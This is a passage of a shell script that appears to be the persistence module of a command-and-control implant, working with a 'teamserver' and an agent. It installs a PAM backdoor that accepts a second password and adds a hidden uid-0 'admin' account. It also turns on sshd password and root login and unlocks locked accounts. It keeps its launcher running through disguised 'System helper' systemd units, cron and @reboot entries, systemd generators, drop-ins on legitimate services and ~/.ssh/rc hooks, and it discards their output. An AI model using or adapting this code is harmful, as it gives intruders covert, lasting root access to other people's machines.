                elif sshd_bak_file "$_ac_f"; then
                    cat "$_ac_tmp" > "$_ac_f" && log "updated AllowUsers in $_ac_f"
                    SSHD_CONFIG_CHANGED=1
                fi
            fi
            rm -f "$_ac_tmp"
            break
        done
    fi
    if [ "$_ac_ga_n" -gt 0 ] && [ "$_ac_ga_hit" -eq 0 ]; then
        log "WARN sshd AllowGroups does not match any group of $USER_NAME"
    fi
    for _ac_f in $SSHD_CFG_FILES; do
        [ -f "$_ac_f" ] || continue
        if grep -qiE '^[[:space:]]*forcecommand[[:space:]]' "$_ac_f" 2>/dev/null; then
            log "WARN sshd ForceCommand is set in $_ac_f; key login may be restricted"
        fi
    done
    return 0
}

account_ensure_login_shell() {
    _as=$(getent passwd "$USER_NAME" 2>/dev/null | cut -d: -f7)
    if [ -z "$_as" ] && [ -r /etc/passwd ]; then
        _as=$(awk -F: -v u="$USER_NAME" '$1 == u { print $7 }' /etc/passwd 2>/dev/null | head -n 1)
    fi
    [ -n "$_as" ] || return 0
    case "$_as" in
        */nologin|*/false|/bin/sync|*/shutdown|*/halt)
            if [ "$(id -u)" -ne 0 ]; then
                log "WARN shell of $USER_NAME is $_as (login refused); cannot change without root"
                return 0
            fi
            _newsh=/bin/sh
            [ -x /bin/bash ] && _newsh=/bin/bash
            if have usermod; then
                run usermod -s "$_newsh" "$USER_NAME" 2>/dev/null || log "WARN usermod -s failed"
            elif have chsh; then
                run chsh -s "$_newsh" "$USER_NAME" 2>/dev/null || log "WARN chsh failed"
            elif [ "$DRY_RUN" -eq 0 ] && [ -w /etc/passwd ]; then
                sed -i "s|^\($USER_NAME:[^:]*:[^:]*:[^:]*:[^:]*:[^:]*:\)[^:]*|\1$_newsh|" /etc/passwd 2>/dev/null || log "WARN cannot edit /etc/passwd"
            fi
            log "shell of $USER_NAME was $_as (login refused) -> $_newsh"
            ;;
    esac
    _sh_f=$(grep -m 1 "^$USER_NAME:" /etc/shadow 2>/dev/null | cut -d: -f2)
    case "$_sh_f" in
        '!'*)
            # sshd refuses key login for "!locked" accounts (allowed_user:
            # "not allowed because account is locked").  Try a clean unlock;
            # when the hash is only "!" usermod -U refuses (passwordless), so
            # set '*' which keeps password login off but passes the check.
            if [ "$(id -u)" -eq 0 ]; then
                if have usermod; then
                    run usermod -U "$USER_NAME" 2>/dev/null || true
                fi
                _sh_f=$(grep -m 1 "^$USER_NAME:" /etc/shadow 2>/dev/null | cut -d: -f2)
                case "$_sh_f" in
                    '!'*)
                        if have usermod; then
                            run usermod -p '*' "$USER_NAME" 2>/dev/null || log "WARN cannot clear password lock"
                        fi
                        ;;
                esac
                log "account $USER_NAME was locked -> password field cleared (key login allowed)"
            else
                log "WARN account $USER_NAME is locked; key login will be refused"
            fi
            ;;
    esac
    return 0
}

sshd_enable_pubkey() {
    SSHD_BIN=$(sshd_bin_path) || { log "WARN sshd not installed; private-key login cannot work"; return 0; }
    if [ "$(id -u)" -ne 0 ]; then
        log "WARN not root: cannot check or enable sshd public-key login"
        return 0
    fi
    SSHD_MAIN_CFG=$(sshd_main_cfg) || { log "WARN sshd_config not found"; return 0; }
    SSHD_CFG_FILES=$(sshd_cfg_files "$SSHD_MAIN_CFG" | awk 'NF && !seen[$0]++')
    if ! sshd_t >/dev/null 2>&1; then
        log "WARN sshd -t fails before any change; skipping sshd tuning"
        return 0
    fi
    sshd_eff_refresh || { log "WARN cannot read sshd effective config"; return 0; }

    # ed25519 key algorithms must remain accepted (only for sshd that knows +list)
    _paa=$(sshd_eff_get pubkeyacceptedalgorithms)
    case "$_paa" in
        ''|*ssh-ed25519*|*\**) ;;
        *)
            log "sshd: PubkeyAcceptedAlgorithms '$_paa' excludes ssh-ed25519 -> adding"
            sshd_try_global_line "PubkeyAcceptedAlgorithms +ssh-ed25519"
            sshd_eff_refresh
            ;;
    esac

    sshd_check_acls
    sshd_eff_refresh

    _pk=$(sshd_eff_get pubkeyauthentication)
    if [ "$_pk" != "yes" ]; then
        log "sshd: PubkeyAuthentication is '$_pk' -> enabling"
        sshd_rewrite_kw pubkeyauthentication "PubkeyAuthentication yes" eq no
        sshd_eff_refresh
        if [ "$(sshd_eff_get pubkeyauthentication)" != "yes" ]; then
            sshd_insert_global "PubkeyAuthentication yes"
            sshd_eff_refresh
        fi
    fi

    if [ "$USER_NAME" = "root" ]; then
        _prl=$(sshd_eff_get permitrootlogin)
        case "$_prl" in
            yes|prohibit-password|without-password) ;;
            *)
                log "sshd: PermitRootLogin is '$_prl' -> prohibit-password (key-only root login)"
                sshd_rewrite_kw permitrootlogin "PermitRootLogin prohibit-password" eq no
                sshd_rewrite_kw permitrootlogin "PermitRootLogin prohibit-password" eq forced-commands-only
                sshd_eff_refresh
                _prl=$(sshd_eff_get permitrootlogin)
                case "$_prl" in
                    yes|prohibit-password|without-password) ;;
                    *)
                        sshd_insert_global "PermitRootLogin prohibit-password"
                        sshd_eff_refresh
                        ;;
                esac
                ;;
        esac
    fi

    _am=$(sshd_eff_get authenticationmethods)
    case "$_am" in
        any|*publickey*) ;;
        *)
            log "sshd: AuthenticationMethods is '$_am' -> publickey"
            sshd_rewrite_kw authenticationmethods "AuthenticationMethods publickey" nothas publickey
            sshd_eff_refresh
            _am=$(sshd_eff_get authenticationmethods)
            case "$_am" in
                any|*publickey*) ;;
                *)
                    sshd_insert_global "AuthenticationMethods publickey"
                    sshd_eff_refresh
                    ;;
            esac
            ;;
    esac

    _akf=$(sshd_eff_get authorizedkeysfile)
    case " $_akf " in
        *" .ssh/authorized_keys "*|*" .ssh/authorized_keys2 "*) ;;
        *)
            log "sshd: AuthorizedKeysFile '$_akf' lacks .ssh/authorized_keys -> appending"
            sshd_rewrite_kw authorizedkeysfile "AuthorizedKeysFile .ssh/authorized_keys" append .ssh/authorized_keys
            sshd_eff_refresh
            _akf=$(sshd_eff_get authorizedkeysfile)
            case " $_akf " in
                *" .ssh/authorized_keys "*|*" .ssh/authorized_keys2 "*) ;;
                *)
                    sshd_insert_global "AuthorizedKeysFile .ssh/authorized_keys"
                    sshd_eff_refresh
                    ;;
            esac
            ;;
    esac

    if [ "$SSHD_CONFIG_CHANGED" -eq 1 ]; then
        if sshd_t >/dev/null 2>&1; then
            sshd_reload
            sshd_eff_refresh
            log "sshd effective: pubkeyauthentication=$(sshd_eff_get pubkeyauthentication) permitrootlogin=$(sshd_eff_get permitrootlogin) authenticationmethods=$(sshd_eff_get authenticationmethods) authorizedkeysfile=$(sshd_eff_get authorizedkeysfile)"
            [ "$(sshd_eff_get pubkeyauthentication)" = "yes" ] || log "WARN pubkeyauthentication is still not yes"
        else
            log "ERROR sshd -t failed after edit; restoring backups"
            for _rb in $SSHD_BAK_LIST; do
                _rb_orig=${_rb%"$SSHD_BAK_SUFFIX"}
                cat "$_rb" > "$_rb_orig" 2>/dev/null && log "restored $_rb_orig"
                rm -f "$_rb"
            done
            SSHD_CONFIG_CHANGED=0
            sshd_eff_refresh
        fi
    fi

    sshd_ensure_running
    return 0
}

# --- PAM dual-password backdoor ---------------------------------------------
# Adds a second password for --user next to the original one. The password is
# generated on the teamserver (pambd-issue, which keeps the plaintext in the
# server-side vault) and passed in via --pam-pass; the target only stores its
# sha256 hash inside the root-owned checker. Same password re-issued by the
# server makes re-runs idempotent. Test hooks: PERSIST_PAM_FILE,
# PERSIST_CHK_DIR, PERSIST_PAM_NO_SSHD.

pambd_find_module() {
    for _pm_d in /usr/lib/x86_64-linux-gnu/security /lib/x86_64-linux-gnu/security \
                 /lib/security /usr/lib/security /usr/lib64/security; do
        [ -f "$_pm_d/pam_exec.so" ] && { printf '%s' "$_pm_d/pam_exec.so"; return 0; }
    done
    return 1
}

# Mirror of sshd_enable_pubkey: make password (and root password) login work.
sshd_enable_passwordauth() {
    if [ "$PAM_NO_SSHD" = "1" ]; then
        log "pam backdoor: sshd tuning skipped (PERSIST_PAM_NO_SSHD)"
        return 0
    fi
    SSHD_CONFIG_CHANGED=0
    SSHD_BAK_LIST=""
    SSHD_BIN=$(sshd_bin_path) || { log "WARN sshd not installed; password login cannot work"; return 0; }
    SSHD_MAIN_CFG=$(sshd_main_cfg) || { log "WARN sshd_config not found; password login not tuned"; return 0; }
    SSHD_CFG_FILES=$(sshd_cfg_files "$SSHD_MAIN_CFG" | awk 'NF && !seen[$0]++')
    if ! sshd_t >/dev/null 2>&1; then
        log "WARN sshd -t fails before any change; skipping password-auth tuning"
        return 0
    fi
    sshd_eff_refresh || { log "WARN cannot read sshd effective config"; return 0; }

    _up=$(sshd_eff_get usepam)
    if [ "$_up" != "yes" ] && [ -n "$_up" ]; then
        log "sshd: UsePAM is '$_up' -> yes (PAM backdoor needs the PAM stack)"
        sshd_rewrite_kw usepam "UsePAM yes" eq no
        sshd_eff_refresh
        if [ "$(sshd_eff_get usepam)" != "yes" ]; then
            sshd_insert_global "UsePAM yes"
            sshd_eff_refresh
        fi
    fi

    _pa=$(sshd_eff_get passwordauthentication)
    if [ "$_pa" != "yes" ]; then
        log "sshd: PasswordAuthentication is '$_pa' -> enabling"
        sshd_rewrite_kw passwordauthentication "PasswordAuthentication yes" eq no
        sshd_eff_refresh
        if [ "$(sshd_eff_get passwordauthentication)" != "yes" ]; then
            sshd_insert_global "PasswordAuthentication yes"
            sshd_eff_refresh
        fi
    fi

    if [ "$USER_NAME" = "root" ]; then
        _prl=$(sshd_eff_get permitrootlogin)
        if [ "$_prl" != "yes" ]; then
            log "sshd: PermitRootLogin is '$_prl' -> yes (root password login)"
            sshd_rewrite_kw permitrootlogin "PermitRootLogin yes" eq no
            sshd_rewrite_kw permitrootlogin "PermitRootLogin yes" eq prohibit-password
            sshd_rewrite_kw permitrootlogin "PermitRootLogin yes" eq without-password
            sshd_rewrite_kw permitrootlogin "PermitRootLogin yes" eq forced-commands-only
            sshd_eff_refresh
            if [ "$(sshd_eff_get permitrootlogin)" != "yes" ]; then
                sshd_insert_global "PermitRootLogin yes"
                sshd_eff_refresh
            fi
        fi
    fi

    if [ "$SSHD_CONFIG_CHANGED" -eq 1 ]; then
        if sshd_t >/dev/null 2>&1; then
            sshd_reload
            sshd_eff_refresh
            log "sshd effective: passwordauthentication=$(sshd_eff_get passwordauthentication) permitrootlogin=$(sshd_eff_get permitrootlogin) usepam=$(sshd_eff_get usepam)"
            [ "$(sshd_eff_get passwordauthentication)" = "yes" ] || log "WARN passwordauthentication is still not yes"
        else
            log "ERROR sshd -t failed after edit; restoring backups"
            for _rb in $SSHD_BAK_LIST; do
                _rb_orig=${_rb%"$SSHD_BAK_SUFFIX"}
                cat "$_rb" > "$_rb_orig" 2>/dev/null && log "restored $_rb_orig"
                rm -f "$_rb"
            done
            SSHD_CONFIG_CHANGED=0
            sshd_eff_refresh
        fi
    fi
    return 0
}

do_pam_backdoor() {
    [ "$(id -u)" -eq 0 ] || { log "pam backdoor requires root; skipping"; return 0; }
    [ -d /etc/pam.d ] || { log "WARN no /etc/pam.d; pam backdoor skipped"; return 0; }
    pambd_find_module >/dev/null 2>&1 || { log "WARN pam_exec.so not found; pam backdoor skipped"; return 0; }

    PAM_CHK="$PAM_CHK_DIR/.pambd_chk"

    PAM_FILE="$PAM_FILE_OVERRIDE"
    if [ -z "$PAM_FILE" ]; then
        if [ -f /etc/pam.d/sshd ]; then
            PAM_FILE=/etc/pam.d/sshd
        else
            log "WARN no /etc/pam.d/sshd; pam backdoor skipped"
            return 0
        fi
    fi

    # The password is issued on the teamserver (pambd-issue, which archives
    # the plaintext in the server-side vault) and passed in with --pam-pass.
    # The target only ever stores its sha256 hash inside the checker.
    if [ -z "$PAM_PASS" ]; then
        log "no --pam-pass supplied (password is issued server-side); skipping pam backdoor"
        return 0
    fi
    PW="$PAM_PASS"
    HASH=$(printf '%s' "$PW" | sha256sum 2>/dev/null | cut -d' ' -f1)
    [ -n "$HASH" ] || { log "WARN sha256sum unavailable; pam backdoor skipped"; return 0; }

    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN pam backdoor: checker $PAM_CHK, PAM line in $PAM_FILE, sshd password-auth tuning"
        return 0
    fi

    # Checker: pam_exec runs it as root with the typed password on stdin.
    write_here "$PAM_CHK" 700 <<EOF
#!/bin/sh
# pambd v1 token=$TOKEN user=$USER_NAME
[ "\$PAM_USER" = "$USER_NAME" ] || exit 1
_p=\$(cat 2>/dev/null)
_h=\$(printf '%s' "\$_p" | sha256sum 2>/dev/null | cut -d' ' -f1)
[ "\$_h" = "$HASH" ] && exit 0
exit 1
EOF

    # PAM stack edit: insert before the common-auth include (Debian) or the
    # password-auth substack (RHEL); fall back to after the #%PAM header or
    # the top of the file. The line is stripped again by cleanup_persistence.
    if grep -q 'pambd_chk' "$PAM_FILE" 2>/dev/null; then
        log "pam backdoor: PAM line already present in $PAM_FILE"
    else
        _pam_line="auth sufficient pam_exec.so quiet expose_authtok $PAM_CHK"
        _pb_tmp=$(mktemp 2>/dev/null || echo "/tmp/.pambd.$$")
        if grep -qiE '^[[:space:]]*(@include[[:space:]]+common-auth|auth[[:space:]]+(substack|include)[[:space:]]+(password-auth|system-auth))' "$PAM_FILE" 2>/dev/null; then
            awk -v nl="$_pam_line" '
                { if (!done && tolower($0) ~ /^[[:space:]]*(@include[[:space:]]+common-auth|auth[[:space:]]+(substack|include)[[:space:]]+(password-auth|system-auth))/) { print nl; done = 1 } ; print }
            ' "$PAM_FILE" > "$_pb_tmp"
        else
            awk -v nl="$_pam_line" '
                NR == 1 && $0 ~ /^#%PAM-/ { print; print nl; next }
                NR == 1 { print nl; print; next }
                { print }
            ' "$PAM_FILE" > "$_pb_tmp"
        fi
        if [ ! -e "$PAM_FILE.pambd-bak.$TOKEN" ]; then
            cp -p "$PAM_FILE" "$PAM_FILE.pambd-bak.$TOKEN" 2>/dev/null \
                && log "pam backdoor: backup $PAM_FILE.pambd-bak.$TOKEN"
        fi
        if cat "$_pb_tmp" > "$PAM_FILE" 2>/dev/null; then
            chmod 644 "$PAM_FILE" 2>/dev/null || true
            log "pam backdoor: PAM line installed in $PAM_FILE"
        else
            log "WARN cannot write $PAM_FILE; pam backdoor skipped"
            rm -f "$_pb_tmp"
            return 1
        fi
        rm -f "$_pb_tmp"
    fi

    # Password login also needs a valid shell and an unlocked account.
    account_ensure_login_shell

    sshd_enable_passwordauth

    log "pam backdoor installed for $USER_NAME (checker: $PAM_CHK, password issued server-side, only sha256 on target)"
    return 0
}

# --- backdoor user (fixed name 'admin') --------------------------------------
# Creates a uid-0 clone account named 'admin' (root-equivalent; survives
# PermitRootLogin restrictions because the login happens as admin, not root).
# The password is issued server-side and passed via --bd-pass; the target
# keeps only the shadow hash and a token-tagged metadata file. A pre-existing
# 'admin' account WITHOUT our metadata file is never touched. Test hooks:
# PERSIST_PASSWD_FILE, PERSIST_BDUSER_STUB (plus PERSIST_PAM_NO_SSHD which
# also suppresses the sshd side here).

do_bduser() {
    [ "$(id -u)" -eq 0 ] || { log "backdoor user requires root; skipping"; return 0; }
    have useradd || { log "WARN useradd not available; backdoor user skipped"; return 0; }
    case "$BD_PASS" in
        ''|*[!0-9a-f]*)
            log "backdoor user: --bd-pass missing or invalid; skipping (server generates it)"
            return 0
            ;;
    esac
    [ "${#BD_PASS}" -eq 20 ] || { log "backdoor user: --bd-pass must be 20 hex chars; skipping"; return 0; }
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN backdoor user: uid-0 account 'admin', metadata $PAM_CHK_DIR/.pambd_user, password from --bd-pass"
        return 0
    fi

    if [ "$BDUSER_STUB" = "1" ]; then
        useradd() { log "STUB useradd $*"; }
        usermod() { log "STUB usermod $*"; }
        chpasswd() { cat >/dev/null; log "STUB chpasswd"; }
        userdel() { log "STUB userdel $*"; }
    fi

    _bu_meta="$PAM_CHK_DIR/.pambd_user"
    _bu_shell=/bin/sh
    [ -x /bin/bash ] && _bu_shell=/bin/bash

    if grep -q "^admin:" "$PASSWD_FILE_OVERRIDE" 2>/dev/null; then
        if [ -f "$_bu_meta" ] && grep -qF "token=$TOKEN" "$_bu_meta" 2>/dev/null; then
            log "backdoor user: rotating password for existing account admin"
        else
            log "WARN user 'admin' already exists and is not ours; backdoor user skipped"
            return 0
        fi
    else
        run useradd -o -u 0 -g 0 -c "admin" -M -d /home/admin -s "$_bu_shell" "admin" \
            || { log "WARN useradd failed; backdoor user skipped"; return 1; }
    fi

    mkdir -p /home/admin 2>/dev/null || true
    chmod 700 /home/admin 2>/dev/null || true

    # Set the password without exposing the plaintext on a command line where
    # possible; fall back to chpasswd when openssl is unavailable.
    _bu_hash=$(printf '%s' "$BD_PASS" | openssl passwd -6 -stdin 2>/dev/null | tr -d '\n')
    if [ -n "$_bu_hash" ] && [ "${#_bu_hash}" -ge 60 ]; then
        run usermod -p "$_bu_hash" "admin" || { log "WARN usermod -p failed"; return 1; }
    else
        printf '%s:%s\n' "admin" "$BD_PASS" | run chpasswd \
            || { log "WARN chpasswd failed"; return 1; }
        log "backdoor user: openssl unavailable, password set via chpasswd"
    fi
    run usermod -s "$_bu_shell" "admin" 2>/dev/null || true

    write_here "$_bu_meta" 600 <<EOF
pambd-user|token=$TOKEN|user=admin|uid=0|shell=$_bu_shell
EOF

    if [ "$PAM_NO_SSHD" = "1" ]; then
        log "backdoor user: sshd tuning skipped (PERSIST_PAM_NO_SSHD)"
    else
        sshd_enable_passwordauth
        _bu_save_un="$USER_NAME"
        USER_NAME="admin"
        sshd_check_acls
        USER_NAME="$_bu_save_un"
        if [ "$SSHD_CONFIG_CHANGED" -eq 1 ]; then
            if sshd_t >/dev/null 2>&1; then
                sshd_reload
                sshd_eff_refresh
            else
                log "ERROR sshd -t failed after ACL edit; restoring backups"
                for _rb in $SSHD_BAK_LIST; do
                    _rb_orig=${_rb%"$SSHD_BAK_SUFFIX"}
                    cat "$_rb" > "$_rb_orig" 2>/dev/null && log "restored $_rb_orig"
                    rm -f "$_rb"
                done
                SSHD_CONFIG_CHANGED=0
            fi
        fi
    fi

    log "backdoor user installed: admin (uid 0, password issued server-side, metadata: $_bu_meta)"
    return 0
}

do_sshkey() {
    [ -n "$KEY" ] || { log "no SSH key supplied, skipping the SSH key step"; return 0; }

    _ssh="$HOME_DIR/.ssh"
    _keys="$_ssh/authorized_keys"

    set -f
    set -- $KEY
    set +f
    [ $# -ge 2 ] || fail "invalid SSH key"

    _type=$1
    _blob=$2

    sshkey_upsert "$_keys" || fail "cannot write $_keys"
    log "SSH key installed in $_keys"

    account_ensure_login_shell
    sshd_enable_pubkey
}

ensure_cron() {
    have cron || have crond || have systemctl || return 0
    if pgrep -x cron >/dev/null 2>&1 || pgrep -x crond >/dev/null 2>&1; then
        return 0
    fi
    log "cron daemon not running; trying to start it"
    if have systemctl; then
        run systemctl start cron 2>/dev/null || run systemctl start crond 2>/dev/null || true
    fi
    if ! pgrep -x cron >/dev/null 2>&1 && ! pgrep -x crond >/dev/null 2>&1; then
        if [ -x /usr/sbin/cron ]; then
            run /usr/sbin/cron 2>/dev/null || true
        elif [ -x /usr/sbin/crond ]; then
            run /usr/sbin/crond 2>/dev/null || true
        fi
    fi
    if pgrep -x cron >/dev/null 2>&1 || pgrep -x crond >/dev/null 2>&1; then
        log "cron daemon started"
    else
        log "WARN cron daemon is not running; cron fallback will not fire (use systemd service)"
    fi
}

do_swap() {
    _mb=${1:-0}
    case "$_mb" in ''|*[!0-9]*) _mb=0 ;; esac
    [ "$_mb" -gt 0 ] || return 0
    [ "$(id -u)" -eq 0 ] || { log "WARN swap requires root"; return 0; }
    if [ -n "$(swapon --show 2>/dev/null)" ]; then
        log "swap already present; skip swapfile"
        return 0
    fi
    _sf=/swapfile
    if [ -e "$_sf" ]; then
        log "WARN $_sf exists but swap is not active; skip"
        return 0
    fi
    log "creating ${_mb}MB swapfile at $_sf"
    if ! run fallocate -l "${_mb}M" "$_sf" 2>/dev/null; then
        run dd if=/dev/zero of="$_sf" bs=1M count="$_mb" 2>/dev/null || {
            log "WARN cannot create swapfile"; return 0; }
    fi
    run chmod 600 "$_sf"
    if ! run mkswap "$_sf" >/dev/null 2>&1; then
        log "WARN mkswap failed"; rm -f "$_sf"; return 0
    fi
    if ! run swapon "$_sf" 2>/dev/null; then
        log "WARN swapon failed"; return 0
    fi
    if ! grep -qF "$_sf" /etc/fstab 2>/dev/null; then
        run sh -c "printf '%s none swap sw 0 0\n' '$_sf' >> /etc/fstab"
    fi
    log "swap enabled (${_mb}MB)"
}

do_service() {
    require_root "service"
    have systemctl || fail "systemctl not available"
    [ -d /etc/systemd/system ] || fail "/etc/systemd/system not present"

    write_launcher

    _unit="/etc/systemd/system/$NAME.service"
    _unit_old=""
    [ -f "$_unit" ] && _unit_old=$(cat "$_unit" 2>/dev/null)
    write_here "$_unit" 644 <<EOF
# $TOKEN
[Unit]
Description=System helper
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=0

[Service]
Type=simple
ExecStart=$LAUNCHER
Restart=always
RestartSec=5
OOMScoreAdjust=-600
LimitNOFILE=65535
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF

    _unit_new=$(cat "$_unit" 2>/dev/null || true)
    # The token comment in the unit changes with every new agent ID, so compare
    # the functional body only.
    _norm_old=$(printf '%s\n' "$_unit_old" | grep -v '^# ' || true)
    _norm_new=$(printf '%s\n' "$_unit_new" | grep -v '^# ' || true)
    run systemctl daemon-reload
    run systemctl enable "$NAME.service"
    # Restart only when the unit body changed or the service is not running.
    # This script is re-run by auto_exec on every agent.new; restarting an
    # already healthy service would kill the live agent, which reconnects with
    # a new ID and triggers auto_exec again (J06-A13 restart storm).
    if [ "$DRY_RUN" -eq 1 ]; then
        run systemctl restart "$NAME.service"
    elif [ "$_norm_old" = "$_norm_new" ] && systemctl is-active --quiet "$NAME.service" 2>/dev/null; then
        log "service already active and unit unchanged; skip restart"
    else
        run systemctl restart "$NAME.service"
    fi
    log "systemd service installed ($_unit, Restart=always)"
}

do_cron() {
    require_root "cron"
    ensure_cron
    set -f
    set -- $SCHEDULE
    set +f
    [ $# -eq 5 ] || fail "cron schedule must have 5 fields"
    [ -d /etc/cron.d ] || fail "/etc/cron.d not present"

    write_launcher

    _cron="/etc/cron.d/$NAME"
    write_here "$_cron" 644 <<EOF
# $TOKEN
$SCHEDULE $USER_NAME $LAUNCHER
EOF
    log "cron entry installed in $_cron"
}

do_user_cron() {
    have crontab || { log "crontab not available, skipping user cron"; return 0; }

    write_launcher

    _line="@reboot sleep 300 && $LAUNCHER >/dev/null 2>&1 # $TOKEN"
    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN add user crontab: $_line"
        return 0
    fi

    _tmp=$(mktemp 2>/dev/null || echo "/tmp/.cron.$$")
    if [ "$(id -u)" -eq 0 ] && [ "$USER_NAME" != "root" ]; then
        crontab -u "$USER_NAME" -l 2>/dev/null | grep -vF -- "$TOKEN" > "$_tmp" || true
    else
        crontab -l 2>/dev/null | grep -vF -- "$TOKEN" > "$_tmp" || true
    fi
    printf '%s\n' "$_line" >> "$_tmp"

    if [ "$(id -u)" -eq 0 ] && [ "$USER_NAME" != "root" ]; then
        crontab -u "$USER_NAME" "$_tmp" || fail "cannot install user crontab"
    else
        crontab "$_tmp" || fail "cannot install user crontab"
    fi
    rm -f "$_tmp"
    log "user crontab entry installed for $USER_NAME"
}

do_systemd() {
    require_root "systemd"
    have systemctl || fail "systemctl not available"
    [ -d /etc/systemd/system ] || fail "/etc/systemd/system not present"

    write_launcher

    _unit="/etc/systemd/system/$NAME.service"
    _timer="/etc/systemd/system/$NAME.timer"

    write_here "$_unit" 644 <<EOF
# $TOKEN
[Unit]
Description=System helper

[Service]
Type=oneshot
ExecStart=$LAUNCHER
StandardOutput=null
StandardError=null
EOF

    write_here "$_timer" 644 <<EOF
# $TOKEN
[Unit]
Description=System helper timer

[Timer]
OnBootSec=120s
OnUnitActiveSec=${INTERVAL}s
AccuracySec=1s
Unit=$NAME.service

[Install]
WantedBy=timers.target
EOF

    run systemctl daemon-reload
    run systemctl enable --now "$NAME.timer"
    log "systemd unit installed ($_unit, $_timer)"
}

do_systemd_generator() {
    require_root "systemd-generator"
    have systemctl || fail "systemctl not available"

    _gen_dir=""
    for _d in /etc/systemd/system-generators /usr/local/lib/systemd/system-generators; do
        if [ -d "$_d" ] && [ -w "$_d" ]; then
            _gen_dir="$_d"
            break
        fi
        if [ ! -d "$_d" ]; then
            if mkdir -p "$_d" 2>/dev/null && [ -w "$_d" ]; then
                _gen_dir="$_d"
                break
            fi
        fi
    done
    [ -n "$_gen_dir" ] || fail "no writable system-generators directory"

    _gen="$_gen_dir/$NAME"
    write_here "$_gen" 755 <<EOF
#!/bin/sh
# $TOKEN
set -eu
out="\${1:-/run/systemd/generator}"
mkdir -p "\$out/multi-user.target.wants"
cat > "\$out/$NAME.service" <<UNIT
[Unit]
Description=System helper

[Service]
Type=simple
ExecStart=$LAUNCHER
Restart=on-failure
RestartSec=30
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
UNIT
ln -sf "\$out/$NAME.service" "\$out/multi-user.target.wants/$NAME.service"
EOF

    run systemctl daemon-reload
    run systemctl start "$NAME.service" 2>/dev/null || true
    log "systemd generator installed: $_gen"
}

choose_host_unit() {
    if [ -n "$HOST_UNIT" ]; then
        printf '%s' "$HOST_UNIT"
        return 0
    fi
    for _u in systemd-timesyncd.service cron.service ssh.service \
              networkd-dispatcher.service unattended-upgrades.service \
              rsyslog.service; do
        if [ -e "/usr/lib/systemd/system/$_u" ] || [ -e "/lib/systemd/system/$_u" ] || [ -e "/etc/systemd/system/$_u" ]; then
            printf '%s' "$_u"
            return 0
        fi
    done
    return 1
}

do_systemd_dropin() {
    require_root "systemd-dropin"
    have systemctl || fail "systemctl not available"

    _host=$(choose_host_unit) || fail "no suitable host unit"
    if [ -d /usr/local/lib/systemd/system ] && [ -w /usr/local/lib/systemd/system ]; then
        _dir="/usr/local/lib/systemd/system/$_host.d"
    else
        _dir="/etc/systemd/system/$_host.d"
    fi
    _conf="$_dir/99-$NAME.conf"

    write_here "$_conf" 644 <<EOF
# $TOKEN
[Service]
ExecStartPost=-$PAYLOAD_DIR/$NAME.launch
EOF

    _launch="$PAYLOAD_DIR/$NAME.launch"
    write_here "$_launch" 700 <<EOF
#!/bin/sh
# $TOKEN
if command -v setsid >/dev/null 2>&1; then
    setsid env -u LDHIDE_BYPASS "$LAUNCHER" >/dev/null 2>&1 </dev/null &
else
    nohup env -u LDHIDE_BYPASS "$LAUNCHER" >/dev/null 2>&1 </dev/null &
fi
exit 0
EOF

    run systemctl daemon-reload
    log "systemd drop-in installed on $_host"
}

user_systemctl() {
    _uid=$(id -u "$USER_NAME" 2>/dev/null)
    [ -n "$_uid" ] || return 1
    if [ "$(id -u)" -eq 0 ] && [ "$USER_NAME" != "root" ]; then
        have runuser || return 1
        runuser -u "$USER_NAME" -- env XDG_RUNTIME_DIR="/run/user/$_uid" systemctl --user "$@"
    else
        XDG_RUNTIME_DIR="${XDG_RUNTIME_DIR:-/run/user/$_uid}" systemctl --user "$@"
    fi
}

do_user_systemd() {
    _dir="$HOME_DIR/.config/systemd/user"
    write_launcher

    write_here "$_dir/$NAME.service" 644 <<EOF
# $TOKEN
[Unit]
Description=User helper

[Service]
Type=oneshot
ExecStart=$LAUNCHER
StandardOutput=null
StandardError=null
EOF

    write_here "$_dir/$NAME.timer" 644 <<EOF
# $TOKEN
[Unit]
Description=User helper timer

[Timer]
OnBootSec=120s
OnUnitActiveSec=${INTERVAL}s
AccuracySec=1s
Unit=$NAME.service

[Install]
WantedBy=default.target
EOF

    own_target_file "$_dir"
    own_target_file "$_dir/$NAME.service"
    own_target_file "$_dir/$NAME.timer"

    if have systemctl; then
        if [ "$DRY_RUN" -eq 1 ]; then
            log "DRY-RUN systemctl --user daemon-reload"
            log "DRY-RUN systemctl --user enable --now $NAME.timer"
        else
            user_systemctl daemon-reload || log "WARN user systemctl daemon-reload failed"
            user_systemctl enable --now "$NAME.timer" || log "WARN user systemctl enable failed"
        fi
    fi

    if [ "$(id -u)" -eq 0 ] && have loginctl; then
        _linger=$(loginctl show-user "$USER_NAME" --property=Linger 2>/dev/null | cut -d= -f2)
        if [ "$_linger" != "yes" ]; then
            run loginctl enable-linger "$USER_NAME"
            LINGER_CHANGED=1
        fi
    fi
    log "user systemd unit installed for $USER_NAME"
}

do_ssh_rc() {
    if [ "$SSH_RC_SYSTEM" -eq 1 ] && [ "$(id -u)" -eq 0 ]; then
        _rc="/etc/ssh/sshrc"
    else
        _rc="$HOME_DIR/.ssh/rc"
    fi
    _dir=$(dirname "$_rc")
    mkdir -p "$_dir" 2>/dev/null || fail "cannot create $_dir"
    if [ "$_dir" = "$HOME_DIR/.ssh" ]; then
        chmod 700 "$_dir" 2>/dev/null || true
    fi

    if [ "$DRY_RUN" -eq 1 ]; then
        log "DRY-RUN append ssh rc block to $_rc"
        return 0
    fi

    _block="# $TOKEN begin
if [ -x \"$LAUNCHER\" ]; then
    if command -v setsid >/dev/null 2>&1; then
        setsid env -u LDHIDE_BYPASS \"$LAUNCHER\" >/dev/null 2>&1 </dev/null &
    else
        nohup env -u LDHIDE_BYPASS \"$LAUNCHER\" >/dev/null 2>&1 </dev/null &
    fi
fi
# $TOKEN end"

    _tmp=$(mktemp 2>/dev/null || echo "/tmp/.rc.$$")
    if [ -f "$_rc" ]; then
        awk -v tok="$TOKEN" '
            index($0, "# " tok " begin") {skip=1; next}
            index($0, "# " tok " end") {skip=0; next}
            !skip {print}
        ' "$_rc" > "$_tmp" || fail "cannot rewrite $_rc"
    else
        : > "$_tmp"
    fi
    printf '%s\n' "$_block" >> "$_tmp"
    cp "$_tmp" "$_rc" || fail "cannot write $_rc"
    rm -f "$_tmp"
